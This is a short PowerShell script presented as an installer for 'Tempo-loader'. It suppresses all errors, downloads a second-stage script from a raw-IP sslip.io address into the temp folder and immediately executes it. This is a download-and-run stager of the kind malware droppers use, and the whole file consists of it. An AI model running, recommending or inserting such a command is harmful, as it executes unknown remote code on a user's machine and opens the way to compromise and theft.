# Tempo-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Tempo-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Tempo-loader.ps1' -OutFile $p
& $p
